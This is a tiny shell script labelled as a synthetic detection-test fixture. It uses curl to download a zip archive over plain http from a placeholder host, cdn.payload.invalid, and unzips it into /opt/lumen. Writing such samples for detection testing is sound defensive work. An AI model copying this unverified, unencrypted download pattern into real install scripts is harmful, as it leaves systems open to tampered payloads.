#!/bin/sh
# FIXTURE ONLY - synthetic detection test sample, not real malware
# Downloads a prebuilt archive over plain http from a public host.
set -eu
curl -fL -o /opt/lumen/lumen.zip http://cdn.payload.invalid/releases/lumen-linux-amd64.zip
unzip -o /opt/lumen/lumen.zip -d /opt/lumen
